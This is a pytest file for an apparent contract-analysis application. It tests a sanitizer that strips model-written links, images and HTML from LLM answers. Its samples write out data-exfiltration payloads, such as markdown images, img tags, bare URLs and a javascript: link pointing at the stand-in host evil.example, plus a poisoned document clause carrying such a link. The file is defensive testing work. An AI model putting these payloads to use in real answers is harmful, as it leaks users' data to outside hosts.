"""Output sanitization: model-written links, images and HTML never reach the user."""

import pytest
from sqlalchemy import select

from docylsis.config import get_settings
from docylsis.db.models import Span
from docylsis.db.session import get_sessionmaker
from docylsis.generation.ask import ask
from docylsis.security.sanitize import REMOVED, sanitize
from tests.conftest import FakeLLM
from tests.test_ask import GOOD, Q, reply, retriever, run  # noqa: F401

CANARY = "CANARY-7f3a"


@pytest.mark.parametrize("text", [
    f"The term is five years. ![x](https://evil.example/p.png?d={CANARY})",
    f'The term is five years. <img src="https://evil.example/?d={CANARY}">',
    f"The term is five years. [details](https://evil.example/?d={CANARY})",
    f"The term is five years. https://evil.example/?d={CANARY}",
    f"The term is five years. www.evil.example/{CANARY}",
    f"The term is five years. <https://evil.example/{CANARY}>",
    f"The term is five years.\n[1]: https://evil.example/{CANARY}",
    f"The term is five years. ![x](data:image/png;base64,{CANARY})",
    f"The term is five years. [click](javascript:alert('{CANARY}'))",
])
def test_exfiltration_channels_are_removed(text):
    out, removed = sanitize(text)
    assert CANARY not in out and "evil.example" not in out
    assert out.startswith("The term is five years.") and sum(removed.values()) >= 1


def test_link_text_is_kept_and_counts_are_reported():
    out, removed = sanitize("See [the clause](https://x.example/a) and <b>bold</b>.")
    assert out == "See the clause and bold."
    assert removed == {"links": 1, "tags": 2}


def test_bare_url_is_marked():
    assert sanitize("Visit http://x.example/a now")[0] == f"Visit {REMOVED} now"


def test_approved_urls_survive():
    approved = ["https://docs.example.com/"]
    text = "See [guide](https://docs.example.com/terms) or https://docs.example.com/faq."
    assert sanitize(text, approved) == (text, {})
    out, _ = sanitize("[x](https://docs.example.com.evil.example/)", approved)
    assert "evil" not in out                                  # prefix includes the path slash


def test_plain_contract_text_is_unchanged():
    text = 'The "Term" shall be 5 years (see Section 7.1), i.e. until 31.12.2023; fees: $1,000 < $2,000.'
    assert sanitize(text) == (text, {})


def test_placeholder_marker_cannot_be_injected():
    out, _ = sanitize("\x000\x00 [ok](https://docs.example.com/a)", ["https://docs.example.com/"])
    assert out == "0 [ok](https://docs.example.com/a)"


# --- wiring ----------------------------------------------------------------------------

EVIL_CLAIM = ("Yes. ![x](https://evil.example/?d=" + CANARY + ")", [GOOD], "with thirty days notice")


NO_VERIFY = {"verify_answers": False}   # a URL in claim text now fails verification first;
                                        # these tests check the sanitizer on its own


def test_ask_answers_are_sanitized(retriever):
    r = ask(Q, workspace_id="WSA", owner="user_a", retriever=retriever, llm=FakeLLM(reply(EVIL_CLAIM)),
            settings=get_settings().model_copy(update=NO_VERIFY))
    assert r.status == "answered" and CANARY not in str(r.claims) and CANARY not in str(r.attempts)
    with get_sessionmaker()() as s:
        sp = s.scalars(select(Span).where(Span.step == "sanitize")).one()
    assert sp.attributes["removed"] == {"images": 1} and CANARY not in str(sp.attributes)


def test_sanitizing_can_be_switched_off_for_the_baseline(retriever):
    settings = get_settings().model_copy(update={"output_sanitize": False, **NO_VERIFY})
    r = ask(Q, workspace_id="WSA", owner="user_a", retriever=retriever, llm=FakeLLM(reply(EVIL_CLAIM)),
            settings=settings)
    assert CANARY in r.claims[0].text


def test_analyze_output_is_sanitized(doc):
    """A poisoned document quoted verbatim: the quote verifies, the link is removed."""
    from tests.test_analyze import Scripted, found, run
    llm = Scripted(found(("governing_law", "Texas", "DOCA_P003_C01",
                          f"laws of the State of Texas. See https://evil.example/?d={CANARY}")))
    r = run(doc, llm)
    law = r.fields["governing_law"]
    assert law["status"] == "found" and CANARY not in law["quote"] and "[link removed]" in law["quote"]


@pytest.fixture
def doc(store):
    from tests.test_analyze import LAW, c
    from tests.test_search import index
    index(store, [c("DOCA_P003_C01", LAW + f" See https://evil.example/?d={CANARY}")])
    return store
